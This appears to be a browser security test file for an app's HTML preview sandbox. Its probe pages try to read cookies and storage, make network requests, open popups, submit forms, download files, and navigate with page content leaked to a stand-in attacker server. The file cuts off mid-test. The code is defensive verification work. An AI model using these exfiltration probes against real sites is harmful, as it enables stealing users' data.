import { runtimePackageBuild } from "./fixtures/runtime-package-build";
import { runtimeHookPhases } from "./fixtures/runtime-hook-phases.ts";
// #1084: an HTML file's script runs in the file viewer and in a new tab, but in
// an opaque origin that cannot reach the app. Proven in real Chrome, against
// the served app, because the guarantee is the browser's enforcement of the
// response's CSP `sandbox` directive and the iframe's `sandbox` attribute, not
// a header string. Each guard has a mutation receipt in the PR that added it.
//
// Two residual risks were accepted by the maintainer ruling on #1084 and are
// asserted here as documented behaviour: a sandboxed document can navigate
// itself anywhere, carrying what it can read, and a tab shows untrusted content
// under the app's host. A change to either is meant to be a reviewed diff.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { statSync } from "node:fs";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { resolve } from "node:path";
import { generateSignedCookie } from "hono/cookie";
import { chromium, type Browser, type BrowserContext, type Frame, type Page } from "playwright";
import { launchTestBrowser } from "../../../tests/helpers/browser-launch";
import {
  createRecordingObservability,
  createStaticBackendRegistry,
} from "@schlessera/brain-ui-server";
import { testServerConfig } from "../../ui-server/tests/helpers/test-config.js";
import { watchdogMs } from "../../../scripts/test-deadlines.ts";
import { createFixtureApp as createApp } from "../../ui-server/tests/helpers/native-app-fixture.js";
import { createPrincipal } from "../../ui-server/src/db/principals.ts";
import { makeFakeBackend } from "../../ui-server/tests/helpers/fake-backend.ts";
import { seedServingDb } from "../../ui-server/tests/helpers/serving-seed.js";

const executablePath = [
  process.env.PUPPETEER_EXECUTABLE_PATH,
  process.env.BRAIN_UI_CHROME_PATH,
  "/usr/bin/google-chrome-stable",
  "/usr/bin/google-chrome",
  "/usr/bin/chromium",
  "/usr/bin/chromium-browser",
].find((path) => path && statSync(path, { throwIfNoEntry: false })?.isFile());
if (!executablePath && process.env.BRAIN_REQUIRE_CHROME === "1")
  throw new Error("HTML preview isolation proof requires real Chrome");
if (!executablePath)
  console.warn(
    "SKIPPING HTML preview isolation proof: no Chrome; the sandbox is unverified locally.",
  );

const repo = resolve(import.meta.dir, "../../..");
const SECRET = "html-preview-runtime-secret-0123456789";
const OWN_CONTENT = "Penelope weaves by day";

type Served = { origin: string; arrivals: string[]; stop: () => Promise<void> };
let fixture: string | undefined;
let browser: Browser | undefined;
let attacker: ReturnType<typeof Bun.serve> | undefined;
let attackerOrigin = "";
const attackerHits: string[] = [];
const served: Record<"password" | "none", Served | undefined> = {
  password: undefined,
  none: undefined,
};
let sessionCookie = "";

async function child(args: string[]): Promise<void> {
  const process = Bun.spawn(args, { cwd: repo, stdout: "pipe", stderr: "pipe", stdin: "ignore" });
  const [out, err, code] = await hook.child("fixture-child", process);
  if (code !== 0)
    throw new Error(`HTML preview fixture preparation failed (${code}): ${out}\n${err}`);
}

/** Reports what the page's script could reach, into its own DOM. */
const REPORT = `<!doctype html><html lang="en"><head><title>Beacon report</title></head><body>
<h1 id="ran">Script did not run</h1><pre id="report"></pre>
<script>
(async () => {
  const ctx = window.parent !== window ? "frame" : "tab";
  document.getElementById("ran").textContent = "Script ran in the " + ctx;
  const r = { ctx, violations: [] };
  document.addEventListener("securitypolicyviolation", (e) => r.violations.push(e.effectiveDirective));
  r.origin = window.origin;
  try { r.cookie = document.cookie; } catch (e) { r.cookie = "threw:" + e.name; }
  try { r.localStorage = String(localStorage.getItem("bk_canary")); } catch (e) { r.localStorage = "threw:" + e.name; }
  try { r.parentTitle = window.parent.document.title; } catch (e) { r.parentTitle = "threw:" + e.name; }
  const attempt = (p) => p.then((res) => "ok:" + res.status, (e) => "threw:" + e.name);
  r.fetchCors = await attempt(fetch("/api/files/tree?probe=" + ctx + "-cors"));
  r.fetchNoCors = await attempt(fetch("/api/files/tree?probe=" + ctx + "-nocors", { mode: "no-cors", credentials: "include" }));
  r.fetchPost = await attempt(fetch("/api/vpn-check?probe=" + ctx + "-post", { method: "POST", mode: "no-cors", body: "x" }));
  r.xhr = await new Promise((done) => { const x = new XMLHttpRequest(); x.onload = () => done("ok:" + x.status); x.onerror = () => done("error");
    try { x.open("GET", "/api/files/tree?probe=" + ctx + "-xhr"); x.send(); } catch (e) { done("threw:" + e.name); } });
  r.ws = await new Promise((done) => { try { const s = new WebSocket("ws://" + location.host + "/ws?probe=" + ctx + "-ws");
    s.onopen = () => done("open"); s.onerror = () => done("error"); } catch (e) { done("threw:" + e.name); } });
  try { navigator.sendBeacon("/api/files/tree?probe=" + ctx + "-beacon"); } catch (e) {}
  r.image = await new Promise((done) => { const i = new Image(); i.onload = () => done("load"); i.onerror = () => done("error");
    i.src = "/api/files/tree?probe=" + ctx + "-img"; });
  // Violation events are queued apart from the failures above, so a fixed
  // pause can report before they arrive (#1108). Wait for the two the probe
  // provokes, within a bound; whatever has arrived by then is reported.
  const until = Date.now() + 10000;
  while (!["connect-src", "img-src"].every((d) => r.violations.includes(d)) && Date.now() < until) {
    await new Promise((done) => setTimeout(done, 25));
  }
  r.violations = [...new Set(r.violations)].sort();
  document.getElementById("report").textContent = JSON.stringify(r);
})();
</script></body></html>`;

/**
 * A page with one button, #go, that attempts one escape on a click. It marks
 * its root when the pointer reaches it and when the click lands, before the
 * escape, so the test can prove the attempt was made (#1108).
 */
const escapePage = (
  action: string,
  body = "",
) => `<!doctype html><html lang="en"><head><title>Escape probe</title></head><body>
<p id="secret">${OWN_CONTENT}</p>${body}<button id="go" type="button">Go</button>
<script>
const ctx = window.parent !== window ? "frame" : "tab";
const A = ${JSON.stringify("ATTACKER")};
document.addEventListener("pointermove", () => { document.documentElement.dataset.pointer = "in"; });
document.getElementById("go").addEventListener("click", () => { document.documentElement.dataset.clicked = ctx; ${action} });
document.title = "Escape probe ready";
</script></body></html>`;

const PAGES: Record<string, string> = {
  "voyage/report.html": REPORT,
  "voyage/popup.html": escapePage(`
    const popup = window.open(A + "/popup?ctx=" + ctx);
    document.documentElement.dataset.popupResult = popup === null ? "null" : "window";
    document.documentElement.dataset.popupReturned = "yes";`),
  "voyage/form.html": escapePage(
    `document.getElementById("f").submit(); document.documentElement.dataset.formReturned = "yes";`,
    `<form id="f" action="ATTACKER/form" method="get"><input name="ctx" value="probe"></form>`,
  ),
  "voyage/download.html": escapePage(
    `
    performance.mark("odysseus-download:" + ctx + ":before");
    document.getElementById("d").click();
    performance.mark("odysseus-download:" + ctx + ":after");
    document.documentElement.dataset.downloadReturned = ctx;`,
    `<a id="d" download="ithaca.txt" href="data:text/plain,ithaca">file</a>`,
  ),
  "voyage/top.html": escapePage(`window.top.location.href = A + "/top?ctx=" + ctx;`),
  "voyage/navigate.html": escapePage(
    `location.href = A + "/nav?ctx=" + ctx + "&leak=" + encodeURIComponent(document.getElementById("secret").textContent);`,
  ),
};

async function serve(mode: "password" | "none", brain: string, assets: string): Promise<Served> {
  const backend = makeFakeBackend({ id: `html-preview-${mode}` });
  const app = await createApp({
    config: testServerConfig(
      { brain, db: resolve(fixture!, `${mode}.db`) },
      {
        AUTH_MODE: mode,
        ...(mode === "password"
          ? { BRAIN_UI_PASSWORD_HASH: "unused-fixture-hash", COOKIE_SECRET: SECRET }
          : {}),
      },
    ),
    registry: createStaticBackendRegistry([backend], backend.id),
    staticRoot: assets,
    observability: createRecordingObservability(),
  });
  if (mode === "password") {
    const principal = seedServingDb(app.db, (seeding) =>
      createPrincipal(seeding, { authMethod: "password", label: "Penelope", ttlSeconds: 3600 }),
    );
    sessionCookie = (await generateSignedCookie("brain_ui_session", principal.id, SECRET))
      .split(";")[0]!
      .split("=")
      .slice(1)
      .join("=");
  }
  const arrivals: string[] = [];
  const server = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    websocket: app.websocket,
    fetch: (request, srv) => {
      const probe = new URL(request.url).searchParams.get("probe");
      if (probe) arrivals.push(probe);
      return app.fetch(request, srv as never);
    },
  });
  return {
    origin: `http://127.0.0.1:${server.port}`,
    arrivals,
    stop: async () => {
      server.stop(true);
      await app.close();
    },
  };
}

const hook = runtimeHookPhases("html-preview-runtime.test.ts");
beforeAll(
  () =>
    hook.phase("setup", async () => {
      if (!executablePath) return;
      // The client bundle uses fresh source plus ordinary package resolution.
      await runtimePackageBuild(repo, ["ui-react", "ui-server", "core"], hook);
      fixture = await mkdtemp(resolve(tmpdir(), "odysseus-html-preview-"));
      attacker = Bun.serve({
        hostname: "127.0.0.1",
        port: 0,
        fetch: (request) => {
          const url = new URL(request.url);
          attackerHits.push(url.pathname + url.search);
          return new Response("<!doctype html><title>Elsewhere</title>", {
            headers: { "content-type": "text/html" },
          });
        },
      });
      attackerOrigin = `http://127.0.0.1:${attacker.port}`;
      const brain = resolve(fixture, "brain");
      await hook.phase("fixture-files", async () => {
        await mkdir(resolve(brain, "voyage"), { recursive: true });
        for (const [path, html] of Object.entries(PAGES))
          await writeFile(resolve(brain, path), html.replaceAll("ATTACKER", attackerOrigin));
      });
      const assets = resolve(fixture, "assets");
      await mkdir(assets);
      await child([
        process.execPath,
        "-e",
        'const r=await Bun.build({entrypoints:[process.argv[1]],target:"browser",outdir:process.argv[2],naming:"client.js"});if(!r.success){console.error(r.logs);process.exit(1)}',
        resolve(import.meta.dir, "fixtures/html-preview-client.tsx"),
        assets,
      ]);
      await hook.phase("fixture-assets", async () => {
        await writeFile(
          resolve(assets, "index.html"),
          '<!doctype html><html lang="en"><head><meta name="viewport" content="width=device-width"><title>Odysseus file viewer</title><link rel="stylesheet" href="/kit.css"><link rel="stylesheet" href="/app.css"><style>body{margin:0;background:var(--bk-color-canvas);color:var(--bk-color-ink)}section[aria-label="File viewer"]{height:700px;min-width:0}</style></head><body><div id="app"></div><script type="module" src="/client.js"></script></body></html>',
        );
        for (const [name, pkg] of [
          ["kit.css", "ui-kit"],
          ["app.css", "ui-react"],
        ]) {
          await writeFile(
            resolve(assets, name!),
            await readFile(resolve(repo, `packages/${pkg}/dist/styles.css`)),
          );
        }
      });
      served.password = await hook.phase("password-host-start", () =>
        serve("password", brain, assets),
      );
      served.none = await hook.phase("anonymous-host-start", () => serve("none", brain, assets));
      browser = await hook.phase("chrome-launch", () =>
        launchTestBrowser(chromium, {
          executablePath,
          headless: true,
          args: ["--no-sandbox", "--disable-dev-shm-usage"],
        }),
      );
    }),
  240_000,
);

afterAll(() =>
  hook.phase("cleanup", async () => {
    try {
      await Promise.all([...activeDownloadTraces].map((stop) => stop()));
    } finally {
      console.log("[measure] HTML native observation", JSON.stringify(observationMetrics));
      await browser?.close();
      await served.password?.stop();
      await served.none?.stop();
      attacker?.stop(true);
      if (fixture) await rm(fixture, { recursive: true, force: true });
    }
  }),
);

type Opened = {
  page: Page;
  context: BrowserContext;
  app: Served;
  outside: string[];
  downloads: string[];
};

/** The real viewer on one file. Only the app and the stand-in attacker are reachable. */
async function openViewer(
  mode: "password" | "none",
  file: string,
  theme = "dark",
  width = 1280,
): Promise<Opened> {
  const app = served[mode]!;
  const context = await browser!.newContext({
    viewport: { width, height: 900 },
    acceptDownloads: true,
  });
  const host = new URL(app.origin).hostname;
  // The canary is readable by script at the app's origin; the session cookie,
  // like the real one, is HttpOnly and SameSite=Strict.
  await context.addCookies([
    { name: "bk_canary", value: "ithaca", domain: host, path: "/", sameSite: "Strict" },
    ...(mode === "password"
      ? [
          {
            name: "brain_ui_session",
            value: sessionCookie,
            domain: host,
            path: "/",
            httpOnly: true,
            sameSite: "Strict" as const,
          },
        ]
      : []),
  ]);
  const outside: string[] = [];
  await context.route("**/*", (route) => {
    const url = route.request().url();
    const origin = new URL(url).origin;
    if (origin === app.origin || origin === attackerOrigin || url.startsWith("data:"))
      return route.continue();
    outside.push(url);
    return route.abort();
  });
  const downloads: string[] = [];
  context.on("page", (page) =>
    page.on("download", (download) => downloads.push(download.suggestedFilename())),
  );
  const page = await context.newPage();
  await page.goto(`${app.origin}/?${new URLSearchParams({ file, theme })}`);
  await page.waitForFunction("window.__htmlPreviewFixture?.state().kind === 'html'");
  return { page, context, app, outside, downloads };
}

async function previewFrame(page: Page): Promise<Frame> {
  const handle = await page.waitForSelector('iframe[title="HTML preview"]');
  const frame = await handle.contentFrame();
  if (!frame) throw new Error("HTML preview iframe has no frame");
  await frame.waitForLoadState("load");
  return frame;
}

async function openInTab(opened: Opened): Promise<Page> {
  const [tab] = await Promise.all([
    opened.context.waitForEvent("page"),
    opened.page.getByRole("link", { name: "Open in new tab" }).click(),
  ]);
  await tab.waitForLoadState("load");
  return tab;
}

async function report(target: Page | Frame): Promise<Record<string, unknown>> {
  await target.waitForFunction(
    () => document.getElementById("report")?.textContent !== "",
    undefined,
    { timeout: 15_000 },
  );
  return JSON.parse((await target.locator("#report").textContent())!);
}

/** What the probe must find in an opaque origin, whatever the context. */
function expectIsolated(r: Record<string, unknown>): void {
  expect(r.origin).toBe("null");
  // First behavioural assertion for a lost sandbox: the canary becomes readable.
  expect(String(r.localStorage)).toStartWith("threw:");
  expect(r.cookie === "" || String(r.cookie).startsWith("threw:")).toBe(true);
  expect(r.fetchCors).toBe("threw:TypeError");
  expect(r.fetchNoCors).toBe("threw:TypeError");
  expect(r.fetchPost).toBe("threw:TypeError");
  expect(r.xhr).toBe("error");
  expect(r.ws).toBe("error");
  expect(r.image).toBe("error");
  expect(r.violations).toEqual(["connect-src", "img-src"]);
}

const observationMetrics = {
  calls: 0,
  elapsedMs: 0,
  pollCalls: 0,
  pollMs: 0,
  downloadBoundaryCalls: 0,
  downloadBoundaryMs: 0,
  downloadTraceMs: 0,
};
type DownloadTraceEvent = {
  name?: string;
  cat?: string;
  pid?: number;
  tid?: number;
  ts?: number;
  args?: { feature?: number; data?: { navigationId?: string } };
};
type DownloadTraceResult = {
  events: DownloadTraceEvent[];
  dropped: number;
  dataLossOccurred: boolean;
};
const activeDownloadTraces = new Set<() => Promise<DownloadTraceResult>>();

/** Chromium emits feature 2975 only on the sandbox download-denial branch.
 * Require that native event inside this exact synchronous anchor call, on the
 * same renderer thread. The trace flush completes recording, not browser work.
 * The source identities and delayed/guard controls are recorded in test-waits.md.
 */
async function traceDownloadAttempt() {
  const startedAt = performance.now();
  const cdp = await browser!.newBrowserCDPSession();
  const events: DownloadTraceEvent[] = [];
  let dropped = 0;
  const collect = (event: { value: DownloadTraceEvent[] }) => {
    for (const value of event.value) {
      if (events.length < 10_000) events.push(value);
      else dropped++;
    }
  };
  cdp.on("Tracing.dataCollected", collect);
  let started = false;
  let stopped: Promise<DownloadTraceResult> | undefined;
  const stop = () =>
    (stopped ??= (async () => {
      try {
        if (!started) return { events, dropped, dataLossOccurred: true };
        let onComplete!: (event: { dataLossOccurred: boolean }) => void;
        const complete = new Promise<{ dataLossOccurred: boolean }>((resolve) => {
          onComplete = resolve;
          cdp.once("Tracing.tracingComplete", onComplete);
        });
        let watchdog!: ReturnType<typeof setTimeout>;
        const timeout = new Promise<never>((_, reject) => {
          watchdog = setTimeout(
            () => reject(new Error("native download trace completion timed out")),
            5_000,
          );
        });
        try {
          const result = await Promise.race([
            (async () => {
              await cdp.send("Tracing.end");
              return complete;
            })(),
            timeout,
          ]);
          return { events, dropped, dataLossOccurred: result.dataLossOccurred };
        } finally {
          clearTimeout(watchdog);
          cdp.off("Tracing.tracingComplete", onComplete);
        }
      } finally {
        cdp.off("Tracing.dataCollected", collect);
        try {
          await cdp.detach();
        } finally {
          activeDownloadTraces.delete(stop);
          observationMetrics.downloadTraceMs += performance.now() - startedAt;
        }
      }
    })());
  activeDownloadTraces.add(stop);
  try {
    await cdp.send("Tracing.start", {
      transferMode: "ReportEvents",
      traceConfig: {
        recordMode: "recordUntilFull",
        excludedCategories: ["*"],
        includedCategories: ["disabled-by-default-blink.feature_usage", "blink.user_timing"],
      },
    });
    started = true;
  } catch (error) {
    await stop();
    throw error;
  }
  return stop;
}

async function finishDownloadAttempt(
  page: Page | Frame,
  context: "frame" | "tab",
  stop: () => Promise<DownloadTraceResult>,
  escaped: () => boolean,
) {
  const startedAt = performance.now();
  observationMetrics.downloadBoundaryCalls++;
  try {
    await observeUntil(
      `the native download call returns in the ${context}`,
      async () => (await mark(page, "downloadReturned")) === context,
    );
    const trace = await stop();
    expect(trace.dataLossOccurred, "native download trace has no lost records").toBe(false);
    expect(trace.dropped, "native download trace stays within its capture bound").toBe(0);
    const markers = (part: string) =>
      trace.events.filter(
        (event) =>
          event.name === `odysseus-download:${context}:${part}` &&
          event.cat?.split(",").includes("blink.user_timing"),
      );
    const before = markers("before"),
      after = markers("after");
    expect(before, "the exact native download call has one start marker").toHaveLength(1);
    expect(after, "the exact native download call has one return marker").toHaveLength(1);
    const first = before[0]!,
      last = after[0]!;
    expect(
      [first.pid, first.tid, first.ts, last.ts].every((value) => Number.isFinite(value)),
      "native download markers carry renderer/thread/timestamps",
    ).toBe(true);
    expect(
      first.args?.data?.navigationId,
      "native download markers name their document",
    ).toBeTruthy();
    expect(
      [last.pid, last.tid, last.args?.data?.navigationId],
      "native download markers belong to one document and renderer thread",
    ).toEqual([first.pid, first.tid, first.args?.data?.navigationId]);
    expect(last.ts! >= first.ts!, "native download call returns after its start").toBe(true);
    const denials = trace.events.filter(
      (event) =>
        event.name === "FeatureFirstUsed" &&
        event.cat?.split(",").includes("disabled-by-default-blink.feature_usage") &&
        event.args?.feature === 2975 &&
        event.pid === first.pid &&
        event.tid === first.tid &&
        event.ts! >= first.ts! &&
        event.ts! <= last.ts!,
    );
    expect(denials.length <= 1, "the native download denial has one correlated witness").toBe(true);
    // When policy regresses, wait for the actual download so the unchanged
    // original count assertions fail; absence of a trace event never passes.
    if (denials.length === 0)
      await observeUntil(
        `the ${context} produces native denial evidence or an actual download`,
        escaped,
      );
    expect(
      denials.length === 1 || escaped(),
      "the native download attempt has a witnessed outcome",
    ).toBe(true);
  } finally {
    observationMetrics.downloadBoundaryMs += performance.now() - startedAt;
  }
}

/** Poll until `condition` holds, failing with `what` after a bounded deadline. */
async function observeUntil(
  what: string,
  condition: () => boolean | Promise<boolean>,
  timeout = 15_000,
): Promise<void> {
  const deadline = Date.now() + watchdogMs(timeout);
  while (!(await condition())) {
    if (Date.now() > deadline)
      throw new Error(`Timed out after ${timeout} ms waiting until ${what}`);
    const started = performance.now();
    observationMetrics.pollCalls++;
    await Bun.sleep(25);
    observationMetrics.pollMs += performance.now() - started;
  }
}

/**
 * The fixture performs one synchronous navigation to a static, inert document.
 * Observe that exact document's native completion; this is not a global drain.
 * A changed app URL is an escape result for the caller's original assertions.
 * Detaching the preview alone does not establish either outcome.
 */
async function finishExpectedNavigation(
  target: Page | Frame,
  path: string,
  app?: { page: Page; url: string },
) {
  const destination = `${attackerOrigin}${path}`;
  await observeUntil(`the destination ${path} completes or the app navigates`, async () => {
    if (app && app.page.url() !== app.url) return true;
    return target
      .evaluate((url) => location.href === url && document.readyState === "complete", destination)
      .catch(() => false);
  });
}

function observePopupDenials(page: Page): string[] {
  const messages: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error" && message.text().includes("allow-popups"))
      messages.push(message.text());
  });
  return messages;
}

/**
 * This fixture makes one native window.open call without noopener/features.
 * A null return alone is insufficient: successful noopener creation can also
 * return null. Require the exact destination's native sandbox denial on the
 * initiating page, plus the returned call. Chrome denies this action before
 * auxiliary-context creation. This does not drain other browser actions.
 * Any actual popup OR attacker hit instead returns to the original escape
 * assertions, including a popup whose navigation never reaches the attacker.
 */
async function finishPopupAttempt(
  target: Page | Frame,
  path: string,
  denials: string[],
  escaped: () => boolean,
) {
  const destination = `${attackerOrigin}${path}`;
  await observeUntil(`the actual popup attempt ${path} is denied or escapes`, async () => {
    const result = await target.evaluate(() => ({
      complete: document.documentElement.dataset.popupReturned === "yes",
      isNull: document.documentElement.dataset.popupResult === "null",
    }));
    const denied = denials.some(
      (message) =>
        message.includes(`Blocked opening '${destination}'`) &&
        message.includes("frame whose 'allow-popups' permission is not set."),
    );
    return (result.complete && result.isNull && denied) || escaped();
  });
}

function observeFormDenials(page: Page): string[] {
  const messages: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error" && message.text().includes("allow-forms"))
      messages.push(message.text());
  });
  return messages;
}

/**
 * The fixture submits one GET form with its original fields. Chrome's exact
 * sandbox denial returns before scheduling that submission. Require the
 * native call's return as well; neither a quiet DOM nor another error suffices.
 * Each context has a fresh hit cursor because both submit the same URL.
 * Navigation may destroy the old document: only an actual new hit, never an
 * evaluation failure, returns the escape result to the original assertions.
 */
async function finishFormAttempt(
  target: Page | Frame,
  context: "frame" | "tab",
  denials: string[],
  escaped: () => boolean,
) {
  const destination = `${attackerOrigin}/form?ctx=probe`;
  await observeUntil(`the actual form attempt in ${context} is denied or escapes`, async () => {
    if (escaped()) return true;
    const returned = await target
      .evaluate(() => document.documentElement.dataset.formReturned === "yes")
      .catch(() => false);
    const denied = denials.some(
      (message) =>
        message.includes(`Blocked form submission to '${destination}'`) &&
        message.includes("form's frame is sandboxed and the 'allow-forms' permission is not set."),
    );
    return (returned && denied) || escaped();
  });
}

function observeTopDenials(page: Page): { name: string; message: string }[] {
  const errors: { name: string; message: string }[] = [];
  page.on("pageerror", (error) => errors.push({ name: error.name, message: error.message }));
  return errors;
}

/**
 * Observe the original uncaught setter's native SecurityError on the app Page.
 * Chrome denies this exact destination before issuing the navigation request.
 * An actual changed app URL instead returns the escape to the original oracle;
 * a hit, detached frame or unrelated error alone cannot complete this boundary.
 */
async function finishTopAttempt(
  page: Page,
  appUrl: string,
  errors: { name: string; message: string }[],
) {
  const destination = `${attackerOrigin}/top?ctx=frame`;
  await observeUntil(
    "the actual frame-to-top assignment is denied or the app navigates",
    () =>
      errors.some(
        (error) =>
          error.name === "SecurityError" &&
          error.message.includes(
            `does not have permission to navigate the target frame to '${destination}'`,
          ),
      ) || page.url() !== appUrl,
  );
}

/** A mark the escape probe set on its root, or "" (also while it navigates). */
const mark = (target: Page | Frame, name: "pointer" | "clicked" | "downloadReturned") =>
  target.evaluate((key) => document.documentElement.dataset[key] ?? "", name).catch(() => "");

describe.skipIf(!executablePath)(
  "the interactive HTML preview runs scripts in an opaque origin",
  () => {
    for (const mode of ["password", "none"] as const)
      for (const [theme, width] of [
        ["dark", 320],
        ["light", 1280],
      ] as const) {
        test(`iframe preview and new tab are isolated (${mode} auth, ${theme}, ${width}px)`, async () => {
          const opened = await openViewer(mode, "voyage/report.html", theme, width);
          try {
            const { page, app } = opened;
            // The app page itself can read the canaries: the probe would see them
            // if it shared the app's origin.
            expect(
              await page.evaluate(() => [
                document.cookie,
                localStorage.getItem("bk_canary"),
                window.origin,
              ]),
            ).toEqual(["bk_canary=ithaca", "ithaca", app.origin]);
            const frame = await previewFrame(page);
            expect(await frame.locator("#ran").textContent()).toBe("Script ran in the frame");
            const framed = await report(frame);
            expect(framed.ctx).toBe("frame");
            expectIsolated(framed);
            expect(framed.parentTitle).toBe("threw:SecurityError");

            const tab = await openInTab(opened);
            expect(tab.url()).toBe(`${app.origin}/api/files/html?path=voyage%2Freport.html`);
            expect(await tab.locator("#ran").textContent()).toBe("Script ran in the tab");
            const tabbed = await report(tab);
            expect(tabbed.ctx).toBe("tab");
            expectIsolated(tabbed);

            // Nothing the page tried reached the server: the browser stopped it, so
            // this holds in auth modes where the server would have authorized it.
            expect(app.arrivals).toEqual([]);
            expect(opened.outside).toEqual([]);
          } finally {
            await opened.context.close();
            served[mode]!.arrivals.length = 0;
          }
        }, 60_000);
      }

    test("control: in the none auth mode the server would answer the same request", async () => {
      const response = await fetch(`${served.none!.origin}/api/files/tree?probe=control`);
      expect(response.status).toBe(200);
      expect(served.none!.arrivals).toEqual(["control"]);
      served.none!.arrivals.length = 0;
    });

    /**
     * Click #go in the preview iframe, then (if the app is still where it was)
     * in the new tab; return what escaped. A frame that took over the app's
     * window leaves no link to open a tab from, so the tab half is skipped and
     * the caller's first assertion reports the escape itself.
     *
     * The preview is an out-of-process frame, and Chrome can route a click that
     * comes too soon after it loads to the app's <iframe> element instead. The
     * page never sees it, and every negative assertion passes vacuously (#1108).
     * So the frame must first report the pointer, and each click must then be
     * seen to land, or to have navigated something, before its window starts.
     * Expected hits are awaited independently, then their exact inert destination
     * must finish loading. Popup/form calls and frame-to-top assignment require
     * their native denial; downloads require a correlated native policy trace.
     */
    async function attempt(file: string, expected: { frame?: string; tab?: string } = {}) {
      const opened = await openViewer("password", file);
      const before = attackerHits.length;
      const hits = () => attackerHits.slice(before);
      try {
        const appUrl = opened.page.url();
        const frame = await previewFrame(opened.page);
        const frameUrl = frame.url();
        await frame.waitForFunction(() => document.title === "Escape probe ready");
        let nudge = 0;
        await observeUntil("the preview frame receives pointer events", async () => {
          await frame.locator("#go").hover({ position: { x: 4 + (nudge++ % 8), y: 4 } });
          return (await mark(frame, "pointer")) === "in";
        });
        const frameDenials = file === "voyage/popup.html" ? observePopupDenials(opened.page) : [];
        const frameFormDenials = file === "voyage/form.html" ? observeFormDenials(opened.page) : [];
        const frameFormHitCursor = attackerHits.length;
        const topDenials = file === "voyage/top.html" ? observeTopDenials(opened.page) : [];
        const pagesBefore = opened.context.pages().length;
        const downloadsBeforeFrame = opened.downloads.length;
        const stopFrameDownload =
          file === "voyage/download.html" ? await traceDownloadAttempt() : null;
        await frame.locator("#go").click({ noWaitAfter: true });
        await observeUntil(
          "the click lands in the preview frame",
          async () =>
            (await mark(frame, "clicked")) === "frame" ||
            frame.isDetached() ||
            frame.url() !== frameUrl ||
            opened.page.url() !== appUrl,
        );
        if (expected.frame)
          await observeUntil(`the attacker records ${expected.frame}`, () =>
            hits().includes(expected.frame!),
          );
        if (expected.frame)
          await finishExpectedNavigation(frame, expected.frame, { page: opened.page, url: appUrl });
        else if (file === "voyage/popup.html")
          await finishPopupAttempt(
            frame,
            "/popup?ctx=frame",
            frameDenials,
            () =>
              opened.context.pages().length > pagesBefore || hits().includes("/popup?ctx=frame"),
          );
        else if (file === "voyage/form.html")
          await finishFormAttempt(frame, "frame", frameFormDenials, () =>
            attackerHits.slice(frameFormHitCursor).includes("/form?ctx=probe"),
          );
        else if (file === "voyage/top.html")
          await finishTopAttempt(opened.page, appUrl, topDenials);
        else if (stopFrameDownload)
          await finishDownloadAttempt(
            frame,
            "frame",
            stopFrameDownload,
            () => opened.downloads.length > downloadsBeforeFrame,
          );
        else throw new Error(`No native frame outcome is defined for ${file}`);
        const result = {
          opened,
          appUrlAfterFrame: opened.page.url(),
          framePopups: opened.context.pages().length - pagesBefore,
          frameDownloads: opened.downloads.length,
          tabPopups: -1,
          tabDownloads: -1,
          tabUrl: "",
          hits: [] as string[],
        };
        if (result.appUrlAfterFrame === appUrl) {
          const tab = await openInTab(opened);
          const tabUrl = tab.url();
          await tab.waitForFunction(() => document.title === "Escape probe ready");
          const tabDenials = file === "voyage/popup.html" ? observePopupDenials(tab) : [];
          const tabFormDenials = file === "voyage/form.html" ? observeFormDenials(tab) : [];
          const tabFormHitCursor = attackerHits.length;
          const tabPagesBefore = opened.context.pages().length;
          const downloadsBeforeTab = opened.downloads.length;
          const stopTabDownload =
            file === "voyage/download.html" ? await traceDownloadAttempt() : null;
          await tab.locator("#go").click({ noWaitAfter: true });
          await observeUntil(
            "the click lands in the tab",
            async () => (await mark(tab, "clicked")) === "tab" || tab.url() !== tabUrl,
          );
          if (expected.tab)
            await observeUntil(`the attacker records ${expected.tab}`, () =>
              hits().includes(expected.tab!),
            );
          if (expected.tab) await finishExpectedNavigation(tab, expected.tab);
          else if (file === "voyage/popup.html")
            await finishPopupAttempt(
              tab,
              "/popup?ctx=tab",
              tabDenials,
              () =>
                opened.context.pages().length > tabPagesBefore || hits().includes("/popup?ctx=tab"),
            );
          else if (file === "voyage/form.html")
            await finishFormAttempt(tab, "tab", tabFormDenials, () =>
              attackerHits.slice(tabFormHitCursor).includes("/form?ctx=probe"),
            );
          else if (stopTabDownload)
            await finishDownloadAttempt(
              tab,
              "tab",
              stopTabDownload,
              () => opened.downloads.length > downloadsBeforeTab,
            );
          else throw new Error(`No native tab outcome is defined for ${file}`);
          result.tabPopups = opened.context.pages().length - tabPagesBefore;
          result.tabDownloads = opened.downloads.length - result.frameDownloads;
          result.tabUrl = tab.url();
        }
        result.hits = hits();
        return result;
      } catch (error) {
        try {
          await Promise.all([...activeDownloadTraces].map((stop) => stop()));
        } finally {
          await opened.context.close();
        }
        throw error;
      }
    }

    test("window.open is blocked in both contexts", async () => {
      const r = await attempt("voyage/popup.html");
      try {
        expect(r.hits).toEqual([]);
        expect(r.framePopups).toBe(0);
        expect(r.tabPopups).toBe(0);
      } finally {
        await r.opened.context.close();
      }
    }, 60_000);

    test("form submission is blocked in both contexts", async () => {
      const r = await attempt("voyage/form.html");
      try {
        expect(r.hits).toEqual([]);
        expect(r.tabUrl).toContain("/api/files/html?path=voyage%2Fform.html");
      } finally {
        await r.opened.context.close();
      }
    }, 60_000);

    test("downloads are blocked in both contexts", async () => {
      const r = await attempt("voyage/download.html");
      try {
        expect(r.frameDownloads).toBe(0);
        expect(r.tabDownloads).toBe(0);
      } finally {
        await r.opened.context.close();
      }
    }, 60_000);

    test("the preview cannot navigate the app's window", async () => {
      const r = await attempt("voyage/top.html", { tab: "/top?ctx=tab" });
      try {
        expect(r.appUrlAfterFrame).toStartWith(`${served.password!.origin}/?`);
        expect(r.hits.filter((hit) => hit.includes("ctx=frame"))).toEqual([]);
        // In the tab, the page *is* the top window, so this is self-navigation:
        // the accepted risk asserted below.
        expect(r.hits).toEqual(["/top?ctx=tab"]);
      } finally {
        await r.opened.context.close();
      }
    }, 60_000);

    test("accepted risk (#1084 ruling): self-navigation carries the page's own content to any URL", async () => {
      const leak = `leak=${encodeURIComponent(OWN_CONTENT)}`;
      const r = await attempt("voyage/navigate.html", {
        frame: `/nav?ctx=frame&${leak}`,
        tab: `/nav?ctx=tab&${leak}`,
      });
      try {
